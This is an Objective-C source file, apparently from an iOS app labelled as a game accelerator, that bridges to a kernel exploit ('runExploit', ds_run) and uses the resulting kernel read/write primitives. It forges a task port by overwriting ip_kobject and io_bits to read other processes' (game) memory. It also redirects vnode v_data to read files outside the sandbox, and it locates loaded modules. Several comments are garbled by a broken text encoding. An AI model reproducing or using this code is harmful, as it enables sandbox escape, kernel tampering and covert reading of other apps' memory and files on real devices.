//
//  LaraBridge.m
//  UU加速器
//

#import "LaraBridge.h"
#import "darksword.h"
#import "pmap.h"
#import "offsets.h"
#import "utils.h"
#import "vm.h"
#import "vfs.h"
#import "vnode.h"
#import <mach/mach.h>
/* iOS SDK 的 <mach/mach_vm.h> 是 "#error unsupported" 桩，mach_vm_* 原型
 * 需要自己声明（与 KXP.m / KernelPrimitives.m 同做法）。 */
extern kern_return_t mach_vm_read_overwrite(vm_map_t target_task,
                                            mach_vm_address_t address,
                                            mach_vm_size_t size,
                                            mach_vm_address_t data,
                                            mach_vm_size_t *outsize);
#import <fcntl.h>
#import <unistd.h>
#import <objc/message.h>

/*
 * C 回调不能用 [LaraBridge shared]：如果 lara 在 ds_set_log_callback 注册
 * 那一刻就回调，shared 的 dispatch_once 还没返回 → 递归死锁。
 * 用文件级全局 block，完全绕开 shared/init。
 */
static void (^uuLogHandler)(const char *) = nil;
static void (^uuProgressHandler)(double) = nil;

static void uu_ds_log(const char *message) {
    if (!message) return;
    void (^handler)(const char *) = uuLogHandler;
    if (handler) handler(message);
}

static void uu_ds_progress(double progress) {
    void (^handler)(double) = uuProgressHandler;
    if (handler) handler(progress);
}

/* vfs �� klog �յ� boot.trace��resolve/listdir ʧ��ʱ���ܿ���һ��·��
 * ����������ĸ��������� "not in ncache"�� */
static void uu_vfs_klog(const char *message) {
    if (!message) return;
    uu_trace(message);
}

/*
 * 首次启动把 bundle 里的 kernelcache（IMG4/DER）复制到 Documents/kernelcache。
 * 原因：offsets.m 的 kcpath() 只认 Documents/kernelcache，而 Wi-Fi 下
 * house_arrest（apps push）不可用，装机后没有任何办法从主机把 18.8 MB 文件
 * 塞进容器。随包携带后，卸载重装也不再丢偏移源。
 */
static void uu_seed_kernelcache(void) {
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    if (docs.length == 0) return;
    NSString *dst = [docs stringByAppendingPathComponent:@"kernelcache"];
    NSFileManager *fm = [NSFileManager defaultManager];
    if ([fm fileExistsAtPath:dst]) return;
    NSString *src = [NSBundle.mainBundle.bundlePath stringByAppendingPathComponent:@"kernelcache"];
    if (![fm fileExistsAtPath:src]) {
        uu_trace("bridge: no bundled kernelcache to seed");
        return;
    }
    NSError *err = nil;
    if ([fm copyItemAtPath:src toPath:dst error:&err]) {
        uu_trace("bridge: kernelcache seeded from bundle");
    } else {
        uu_trace("bridge: kernelcache seed FAILED");
    }
}

@interface LaraBridge ()
@property (nonatomic) BOOL hooksInstalled;
@property (nonatomic) BOOL offsetsReady;
@end

@implementation LaraBridge

+ (instancetype)shared {
    static LaraBridge *instance = nil;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        instance = [[LaraBridge alloc] init];
    });
    return instance;
}

- (instancetype)init {
    self = [super init];
    if (self) {
        _lastLaraLog = @"";
    }
    return self;
}

- (void)installDefaultHandlersIfNeeded {
    uu_trace("bridge: installHandlers enter");
    if (!self.hooksInstalled) {
        self.hooksInstalled = YES;
        ds_set_log_callback(uu_ds_log);
        uu_trace("bridge: ds_set_log_callback done");
        ds_set_progress_callback(uu_ds_progress);
        uu_trace("bridge: ds_set_progress_callback done");
    }
}

- (void)setLogHandler:(void (^)(const char *))handler {
    uuLogHandler = [handler copy];
}

- (void)setProgressHandler:(void (^)(double))handler {
    uuProgressHandler = [handler copy];
}

- (BOOL)prepareOffsets {
    if (self.offsetsReady) return YES;
    uu_trace("bridge: prepareOffsets enter (local kernelcache only)");
    uu_seed_kernelcache();
    init_offsets();
    offsets_init();
    // 只解析 Documents/kernelcache，绝不在这里下载。
    // grab_kernelcache 会开 HTTPS socket，污染 inp_gencnt，使 socket spray 从
    // 0x34 起跳，在 "looking in search mapping 0/8" 处 panic（12-05 20:08 日志）。
    BOOL ok = emergencyfixfunctiontobereplacedlateronquestionmark();
    if (ok) {
        offsets_init();
        self.offsetsReady = YES;
    }
    uu_trace(ok ? "bridge: prepareOffsets OK" : "bridge: prepareOffsets FAILED (no local kernelcache)");
    return ok;
}

- (int)runExploit {
    uu_trace("bridge: runExploit enter");
    int rc = ds_run();
    uu_trace("bridge: runExploit exit");
    return rc;
}

- (BOOL)ready { return ds_is_ready(); }
- (uint64_t)kernelBase { return ds_get_kernel_base(); }
- (uint64_t)kernelSlide { return ds_get_kernel_slide(); }

- (uint64_t)read64:(uint64_t)address { return ds_kread64(address); }
- (uint32_t)read32:(uint64_t)address { return ds_kread32(address); }

- (BOOL)readBytes:(uint64_t)address into:(void *)buffer length:(uint64_t)length {
    if (!buffer || length == 0) return NO;
    if ((address & 0xfffff00000000000ULL) != 0xfffff00000000000ULL) return NO;
    ds_kread(address, buffer, length);
    return YES;
}

- (void)write64:(uint64_t)address value:(uint64_t)value {
    ds_kwrite64(address, value);
}

#pragma mark - AX physical_read (pmap)

- (BOOL)pmapReady {
    return uu_pmap_init() ? YES : NO;
}

- (nullable NSData *)readWithPmapTask:(uint64_t)task address:(uint64_t)address size:(uint64_t)size {
    if (!uu_pmap_init() || size == 0) return nil;
    NSMutableData *data = [NSMutableData dataWithLength:(NSUInteger)size];
    if (!data) return nil;
    uint64_t got = uu_pmap_read(task, address, data.mutableBytes, size);
    if (got == 0) return nil;
    data.length = (NSUInteger)got;
    return data;
}

- (uint64_t)pmapTranslateTask:(uint64_t)task address:(uint64_t)va {
    if (!uu_pmap_init()) return 0;
    uint64_t pa = 0;
    if (!uu_pmap_translate(task, va, &pa)) return 0;
    return pa;
}

- (NSString *)pmapDescribe {
    char buf[512];
    uu_pmap_describe(buf, sizeof(buf));
    return [NSString stringWithUTF8String:buf] ?: @"";
}

#pragma mark - AX 式进程/任务定位

- (uint64_t)findProcessNamed:(NSString *)name {
    if (!ds_is_ready() || name.length == 0) return 0;

    uint64_t p = proc_find_by_name(name.UTF8String);
    if (p) return p;

    /* iOS 18.1 / iPhone16,1 上 allproc/kernproc 的 XPF 偏移未解析，
     * lara 原版 proc_find_by_name 只剩失效的 fallback 地址。
     * 这里用 mach_port_kobject(thread_self) 拿 thread → thread_ro → proc，
     * 沿 proc p_list 遍历，完全绕开 kernproc/allproc。 */
    p = uu_proc_find_by_name_selflist(name.UTF8String);
    uu_trace(p ? "bridge: self-list proc found" : "bridge: self-list proc miss");
    return p;
}

- (uint64_t)taskForProcess:(uint64_t)proc {
    if (!ds_is_ready() || !proc) return 0;
    return proc_task(proc);
}

- (uint32_t)pidForProcess:(uint64_t)proc {
    if (!ds_is_ready() || !proc) return 0;
    uint32_t pid = (uint32_t)ds_kread32(proc + off_proc_p_pid);
    if (pid == 0 || pid > 0x10000) {
        // iPhone16,1 / iOS 18.1 上若 off_proc_p_pid 被错误覆盖，尝试 0x28 兼容位。
        pid = (uint32_t)ds_kread32(proc + 0x28);
    }
    return pid;
}

- (uint64_t)vmMapForTask:(uint64_t)task {
    if (!ds_is_ready() || !task) return 0;
    return task_get_vm_map(task);
}

- (uint64_t)ipcPortObjectForTask:(uint64_t)task port:(mach_port_t)port {
    if (!ds_is_ready() || !task || port == MACH_PORT_NULL) return 0;
    return task_get_ipc_port_object(task, port);
}

- (uint64_t)kobjectForIpcPort:(uint64_t)port {
    if (!ds_is_ready() || !port) return 0;
    return ds_kreadptr(port + off_ipc_port_ip_kobject);
}

#pragma mark - 跨进程读（游戏内存）

- (BOOL)copyRemotePage:(uint64_t)address task:(uint64_t)task into:(void *)buffer {
    if (!ds_is_ready() || !task || !buffer) return NO;
    // 用户态 VA 上限（arm64 用户空间 < 2^47），内核地址不走这条路。
    if (address == 0 || address >= 0x0000800000000000ULL) return NO;

    uint64_t map = task_get_vm_map(task);
    if (!map) return NO;

    uint64_t page = address & ~0xFFFULL;
    // 子映射 / 内核对象不能走 pager 映射：vme_object 字段此时是 submap 指针，
    // 当成 vm_object 解引用会读到非法内核地址（set_target_kaddr 抛异常）。
    uint64_t entry = vmmapfindentry(map, page);
    if (!entry) return NO;
    struct vmmapentry ve = {0};
    ds_kreadbuf(entry, &ve, sizeof(ve));
    if (ve.is_sub_map || ve.vme_kernel_object) return NO;

    struct vmshmem sh = {0};
    @try {
        sh = vmmapremotepage(map, page);
    } @catch (NSException *e) {
        // set_target_kaddr 对非法 vm_object 会抛 dsexception；这里吞掉并跳过该页，
        // 不能让一次探测把整个 App 带走。
        return NO;
    }
    if (!sh.used || !sh.localAddress) {
        if (sh.port) mach_port_deallocate(mach_task_self(), (mach_port_t)sh.port);
        return NO;
    }
    memcpy(buffer, (void *)(uintptr_t)sh.localAddress, 0x1000);
    vm_deallocate(mach_task_self(), (vm_address_t)sh.localAddress, 0x1000);
    if (sh.port) mach_port_deallocate(mach_task_self(), (mach_port_t)sh.port);
    return YES;
}

- (uint64_t)findModuleBaseInTask:(uint64_t)task matching:(NSString *)needle {
    if (!ds_is_ready() || !task || needle.length == 0) return 0;
    uint64_t map = task_get_vm_map(task);
    if (!map) return 0;

    const char *want = needle.UTF8String;
    __block uint64_t found = 0;
    uint8_t *page = malloc(0x1000);
    if (!page) return 0;

    vmmapiterateentries(map, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
        if (found) { *stop = YES; return; }
        if (end <= start || (end - start) < 0x4000) return;
        BOOL got = NO;
        if (uu_pmap_init()) {
            got = (uu_pmap_read(task, start, page, 0x1000) == 0x1000);
        }
        if (!got) got = [self copyRemotePage:start task:task into:page];
        if (!got) return;

        uint32_t magic = *(uint32_t *)page;
        BOOL is64 = (magic == 0xfeedfacf);
        if (!is64 && magic != 0xfeedface) return;

        uint32_t ncmds = *(uint32_t *)(page + 16);
        uint32_t sizeofcmds = *(uint32_t *)(page + 20);
        if (ncmds == 0 || ncmds > 512 || sizeofcmds < 8 || sizeofcmds > 0x3000) return;

        uint32_t off = is64 ? 32 : 28;
        for (uint32_t i = 0; i < ncmds; i++) {
            if (off + 8 > 0x1000) break;
            uint32_t cmd = *(uint32_t *)(page + off);
            uint32_t cmdsize = *(uint32_t *)(page + off + 4);
            if (cmdsize < 8 || off + cmdsize > 0x1000) break;
            if (cmd == 0xd) { // LC_ID_DYLIB
                uint32_t nameOff = *(uint32_t *)(page + off + 8);
                if (nameOff >= 8 && nameOff < cmdsize) {
                    size_t cap = (size_t)(cmdsize - nameOff);
                    const char *name = (const char *)(page + off + nameOff);
                    size_t nlen = strnlen(name, cap);
                    if (nlen < cap && strstr(name, want)) {
                        found = start;
                        *stop = YES;
                        return;
                    }
                }
            }
            off += cmdsize;
        }
    });

    free(page);
    return found;
}

- (uint64_t)findModuleBaseInTask:(uint64_t)task port:(uint32_t)port matching:(NSString *)needle {
    if (!ds_is_ready() || !task || needle.length == 0) return 0;
    if (port == 0) return [self findModuleBaseInTask:task matching:needle];

    uint64_t map = task_get_vm_map(task);
    if (!map) return 0;

    const char *want = needle.UTF8String;
    __block uint64_t found = 0;
    vmmapiterateentries(map, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
        if (found) { *stop = YES; return; }
        if (end <= start || (end - start) < 0x4000) return;
        if (start < 0x10000ULL || start >= 0x0000800000000000ULL) return;
        if (start & 0xFFFULL) return;
        uint64_t size = end - start;
        if (size > 0x4000) size = 0x4000;

        NSData *d = [self readWithTaskPort:port address:start size:size];
        if (!d || d.length < 0x1000) return;
        const uint8_t *page = (const uint8_t *)d.bytes;

        uint32_t magic = *(const uint32_t *)page;
        BOOL is64 = (magic == 0xfeedfacf);
        if (!is64 && magic != 0xfeedface) return;

        uint32_t ncmds = *(const uint32_t *)(page + 16);
        uint32_t sizeofcmds = *(const uint32_t *)(page + 20);
        if (ncmds == 0 || ncmds > 512 || sizeofcmds < 8 || sizeofcmds > 0x3000) return;

        uint32_t off = is64 ? 32 : 28;
        for (uint32_t i = 0; i < ncmds; i++) {
            if (off + 8 > 0x1000) break;
            uint32_t cmd = *(const uint32_t *)(page + off);
            uint32_t cmdsize = *(const uint32_t *)(page + off + 4);
            if (cmdsize < 8 || off + cmdsize > 0x1000) break;
            if (cmd == 0xd) {
                uint32_t nameOff = *(const uint32_t *)(page + off + 8);
                if (nameOff >= 8 && nameOff < cmdsize) {
                    const char *name = (const char *)(page + off + nameOff);
                    if (strstr(name, want)) {
                        found = start;
                        *stop = YES;
                        return;
                    }
                }
            }
            off += cmdsize;
        }
    });
    return found;
}

- (NSArray<NSDictionary<NSString *, NSNumber *> *> *)regionsForTask:(uint64_t)task {
    if (!ds_is_ready() || !task) return @[];
    uint64_t map = task_get_vm_map(task);
    if (!map) return @[];

    NSMutableArray *out = [NSMutableArray arrayWithCapacity:512];
    vmmapiterateentries(map, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
        if (out.count >= 4096) { *stop = YES; return; }
        if (end <= start) return;
        struct vmmapentry ve = {0};
        ds_kreadbuf(entry, &ve, sizeof(ve));
        if (ve.is_sub_map || ve.vme_kernel_object) return;
        [out addObject:@{ @"start": @(start), @"end": @(end), @"prot": @(ve.protection) }];
    });
    return out;
}

#pragma mark - 内核 vnode 文件通道

- (BOOL)prepareVFS {
    static BOOL ready = NO;
    static int attempts = 0;
    static NSTimeInterval lastTry = 0;
    if (ready) return YES;
    if (attempts >= 6) return NO;
    NSTimeInterval now = [NSDate timeIntervalSinceReferenceDate];
    if (now - lastTry < 2.0) return NO;
    lastTry = now;
    attempts++;
    if (!ds_is_ready()) return NO;
    vfs_setlogcallback(uu_vfs_klog);
    int rc = vfs_init();
    ready = (rc == 0) && vfs_isready();
    uu_trace(ready ? "bridge: vfs ready" : "bridge: vfs init failed (will retry)");
    return ready;
}

- (NSArray<NSString *> *)vfsListDir:(NSString *)path {
    if (![self prepareVFS] || path.length == 0) return @[];
    vfs_entry_t *entries = NULL;
    int count = 0;
    if (vfs_listdir(path.UTF8String, &entries, &count) != 0 || !entries) return @[];
    NSMutableArray<NSString *> *out = [NSMutableArray arrayWithCapacity:(NSUInteger)count];
    for (int i = 0; i < count; i++) {
        NSString *name = [NSString stringWithUTF8String:entries[i].name];
        if (name.length) [out addObject:name];
    }
    vfs_freelisting(entries);
    return out;
}

/// 把 from 的 vnode v_data 临时重定向到 to（本 App Documents 下的空文件），
/// 这样 open(to) 读到的是 from 的内容 —— 完全绕开沙盒对 from 的路径限制。
/// 读取完成后恢复 v_data，并删除中间空文件。
- (BOOL)dumpFileViaRedirect:(NSString *)from to:(NSString *)to bytes:(uint64_t *)bytes {
    if (![self prepareVFS] || from.length == 0 || to.length == 0) return NO;

    uint64_t fromVnode = vfs_resolve_vnode(from.UTF8String);
    if (!fromVnode) {
        /* /private/var �� /var �� firmlink ��name cache ��ֻ��һ��
         * ���⣬����ǰ׺���ԣ� */
        NSString *alt = nil;
        if ([from hasPrefix:@"/private/var/"]) {
            alt = [from substringFromIndex:8];              /* -> /var/... */
        } else if ([from hasPrefix:@"/var/"]) {
            alt = [@"/private" stringByAppendingString:from];
        }
        if (alt.length) {
            fromVnode = vfs_resolve_vnode(alt.UTF8String);
            if (fromVnode) uu_trace("bridge: vfs resolve via alt prefix ok");
        }
    }
    if (!fromVnode) {
        uu_trace("bridge: vfs resolve from failed");
        return NO;
    }
    [[NSFileManager defaultManager] createFileAtPath:to contents:nil attributes:nil];
    uint64_t toVnode = vfs_resolve_vnode(to.UTF8String);
    if (!toVnode) {
        uu_trace("bridge: vfs resolve to failed");
        return NO;
    }

    uint64_t origData = ds_kread64(toVnode + off_vnode_v_data);
    uint64_t fromData = ds_kread64(fromVnode + off_vnode_v_data);
    if (!fromData) {
        uu_trace("bridge: vfs from v_data is null");
        return NO;
    }
    ds_kwrite64(toVnode + off_vnode_v_data, fromData);

    NSString *part = [to stringByAppendingString:@".part"];
    [[NSFileManager defaultManager] removeItemAtPath:part error:nil];
    int inFd = open(to.UTF8String, O_RDONLY);
    BOOL ok = NO;
    uint64_t total = 0;
    if (inFd >= 0) {
        int outFd = open(part.UTF8String, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (outFd >= 0) {
            uint8_t *buf = malloc(1 << 20);
            if (buf) {
                ssize_t n = 0;
                while ((n = pread(inFd, buf, 1 << 20, (off_t)total)) > 0) {
                    ssize_t w = write(outFd, buf, (size_t)n);
                    if (w != n) break;
                    total += (uint64_t)n;
                }
                free(buf);
                ok = total > 0;
            }
            close(outFd);
        }
        close(inFd);
    }

    ds_kwrite64(toVnode + off_vnode_v_data, origData);
    [[NSFileManager defaultManager] removeItemAtPath:to error:nil];
    if (ok) {
        [[NSFileManager defaultManager] moveItemAtPath:part toPath:to error:nil];
        if (bytes) *bytes = total;
    } else {
        [[NSFileManager defaultManager] removeItemAtPath:part error:nil];
    }
    return ok;
}

#pragma mark - 任务端口（匿名堆读）

static uint64_t gForgedIPC = 0;
static uint64_t gForgedOrigKobject = 0;
static uint32_t gForgedOrigBits = 0;

- (uint32_t)createTaskPortForTask:(uint64_t)task {
    if (!ds_is_ready() || !task) return 0;
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) return 0;

    // mach_vm_read_overwrite / task_info 的端口参数按 COPY_SEND 取权，
    // 只有 receive right 时 ip_srights == 0，转换直接返回
    // MACH_SEND_INVALID_DEST（0x10000003，13:21 那次 readOK=0 就是它）。
    // 先在同一 name 上补一个 MAKE_SEND，把 ip_srights 抬到 1，再伪造 kobject。
    kern_return_t sr = mach_port_insert_right(mach_task_self(), port, port,
                                              MACH_MSG_TYPE_MAKE_SEND);
    uu_trace(sr == KERN_SUCCESS ? "bridge: task port send right ok"
                                : "bridge: task port send right FAILED");

    uint64_t ipc = task_get_ipc_port_object(task_self(), port);
    if (!ipc) {
        mach_port_deallocate(mach_task_self(), port);
        return 0;
    }
    // 只改一个端口：ip_kobject -> target task，io_bits 的 type 改成 IKOT_TASK(2)。
    // 读路径（mach_vm_read_overwrite）只走 convert_port_to_task，不碰 UI/异常端口。
    uint64_t origK = ds_kread64(ipc + off_ipc_port_ip_kobject);
    uint32_t origB = ds_kread32(ipc);
    gForgedIPC = ipc;
    gForgedOrigKobject = origK;
    gForgedOrigBits = origB;
    ds_kwrite64(ipc + off_ipc_port_ip_kobject, task);
    ds_kwrite32(ipc, (origB & ~0xffu) | 2u);
    uu_trace("bridge: forged task port created");
    return (uint32_t)port;
}

- (NSData *)readWithTaskPort:(uint32_t)port address:(uint64_t)address size:(uint64_t)size {
    if (!port || !address || size == 0 || size > (64u << 20)) return nil;
    void *buf = malloc((size_t)size);
    if (!buf) return nil;
    mach_vm_size_t out = 0;
    kern_return_t kr = mach_vm_read_overwrite((mach_port_t)port,
                                              (mach_vm_address_t)address,
                                              (mach_vm_size_t)size,
                                              (mach_vm_address_t)(uintptr_t)buf,
                                              &out);
    if (kr != KERN_SUCCESS) {
        static int logged = 0;
        if (!logged) {
            logged = 1;
            char line[160];
            snprintf(line, sizeof(line),
                     "bridge: task port read failed kr=0x%x addr=0x%llx size=0x%llx",
                     kr, (unsigned long long)address, (unsigned long long)size);
            uu_trace(line);
        }
        free(buf);
        return nil;
    }
    NSData *data = [NSData dataWithBytes:buf length:(NSUInteger)out];
    free(buf);
    return data;
}

- (void)destroyTaskPort:(uint32_t)port {
    if (!port) return;
    if (gForgedIPC) {
        ds_kwrite64(gForgedIPC + off_ipc_port_ip_kobject, gForgedOrigKobject);
        ds_kwrite32(gForgedIPC, gForgedOrigBits);
        gForgedIPC = 0;
    }
    mach_port_deallocate(mach_task_self(), (mach_port_t)port);
    mach_port_destroy(mach_task_self(), (mach_port_t)port);
}

#pragma mark - 前台 App 监视（FrontBoardServices）

/*
 * SBSCopyFrontmostApplicationDisplayIdentifier 在 iOS 18 上返回 nil（符号还在，
 * 但 XPC 不再给结果），绘制闸门因此永远打不开。FBSDisplayLayoutMonitor 是
 * SpringBoard 自己用的公开面：任何 App 都能拿到当前显示布局的元素列表，
 * 每个元素带 bundleIdentifier 与 level，level 最大的就是最前台窗口。
 */
static id gLayoutMonitor = nil;
static NSString *gFrontBundle = nil;
static NSLock *gLayoutLock = nil;
static CFTimeInterval gLayoutLastLog = 0;

/*
 * 读一次 currentLayout，取 level 最大的元素。
 * FBS 的 transitionHandler 只在「布局变化」时回调：App 冷启动那次前台切换
 * 发生在 monitor 创建之前，之后如果没人再切前台，handler 一次都不会进，
 * gFrontBundle 就永远是 nil（11:25 真机：只有 "layout: monitor started"，
 * 之后 raw=nil 到底）。所以必须主动轮询 currentLayout，不能只等回调。
 */
static NSString *uu_layout_read(id monitor, NSUInteger *countOut) {
    if (!monitor) return nil;
    id layout = ((id (*)(id, SEL))objc_msgSend)(monitor, NSSelectorFromString(@"currentLayout"));
    if (!layout) return nil;
    NSArray *elements = ((id (*)(id, SEL))objc_msgSend)(layout, NSSelectorFromString(@"elements"));
    if (![elements isKindOfClass:[NSArray class]]) return nil;
    if (countOut) *countOut = elements.count;
    NSString *best = nil;
    double bestLevel = -1e9;
    for (id el in elements) {
        NSString *bid = ((id (*)(id, SEL))objc_msgSend)(el, NSSelectorFromString(@"bundleIdentifier"));
        if (![bid isKindOfClass:[NSString class]] || bid.length == 0) continue;
        double lv = ((double (*)(id, SEL))objc_msgSend)(el, NSSelectorFromString(@"level"));
        if (!best || lv >= bestLevel) { best = bid; bestLevel = lv; }
    }
    return best;
}

+ (void)uu_startLayoutMonitor {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gLayoutLock = [NSLock new];
        // FBSDisplayLayoutMonitor 在主线程创建最稳（SpringBoard 自己也是主线程用），
        // 创建过程是异步的，首次查询可能还拿不到，后面轮询会补上。
        dispatch_async(dispatch_get_main_queue(), ^{
        Class cfgCls = NSClassFromString(@"FBSDisplayLayoutMonitorConfiguration");
        Class monCls = NSClassFromString(@"FBSDisplayLayoutMonitor");
        if (!cfgCls || !monCls) {
            uu_trace("layout: FBS classes missing");
            return;
        }
        SEL cfgSel = NSSelectorFromString(@"configurationForDefaultMainDisplayMonitor");
        id cfg = ((id (*)(id, SEL))objc_msgSend)(cfgCls, cfgSel);
        if (!cfg) {
            uu_trace("layout: config nil");
            return;
        }
        // 真实签名是 void (^)(FBSDisplayLayoutTransitionContext *)，
        // 多声明一个参数不会崩（第二个参数是垃圾但不读），这里按单参数写死。
        void (^handler)(id) = ^(id monitor) {
            @try {
                NSUInteger n = 0;
                NSString *best = uu_layout_read(monitor, &n);
                [gLayoutLock lock];
                gFrontBundle = [best copy];
                [gLayoutLock unlock];
                NSString *msg = [NSString stringWithFormat:@"layout: cb n=%lu best=%@",
                                 (unsigned long)n, best ?: @"nil"];
                uu_trace(msg.UTF8String);
            } @catch (NSException *e) {
                uu_trace("layout: handler exception");
            }
        };
        ((void (*)(id, SEL, id))objc_msgSend)(cfg, NSSelectorFromString(@"setTransitionHandler:"), handler);
        gLayoutMonitor = ((id (*)(id, SEL, id))objc_msgSend)(monCls,
                            NSSelectorFromString(@"monitorWithConfiguration:"), cfg);
        // 创建后立刻读一次，不等回调。
        NSUInteger n = 0;
        NSString *first = uu_layout_read(gLayoutMonitor, &n);
        if (first.length) {
            [gLayoutLock lock];
            gFrontBundle = [first copy];
            [gLayoutLock unlock];
        }
        NSString *msg = [NSString stringWithFormat:@"layout: monitor %@ n=%lu best=%@",
                         gLayoutMonitor ? @"started" : @"nil",
                         (unsigned long)n, first ?: @"nil"];
        uu_trace(msg.UTF8String);
        });
    });
}

+ (NSString *)uu_frontBundleFromLayout {
    if (!gLayoutLock) return nil;
    // 主动轮询：每次闸门查询都读一次 currentLayout，2s 落一条诊断。
    NSUInteger n = 0;
    NSString *best = uu_layout_read(gLayoutMonitor, &n);
    if (best.length) {
        [gLayoutLock lock];
        gFrontBundle = [best copy];
        [gLayoutLock unlock];
    }
    CFTimeInterval now = CFAbsoluteTimeGetCurrent();
    if (now - gLayoutLastLog > 2.0) {
        gLayoutLastLog = now;
        NSString *msg = [NSString stringWithFormat:@"layout: poll n=%lu best=%@",
                         (unsigned long)n, best ?: @"nil"];
        uu_trace(msg.UTF8String);
    }
    [gLayoutLock lock];
    NSString *s = gFrontBundle;
    [gLayoutLock unlock];
    return s;
}

@end
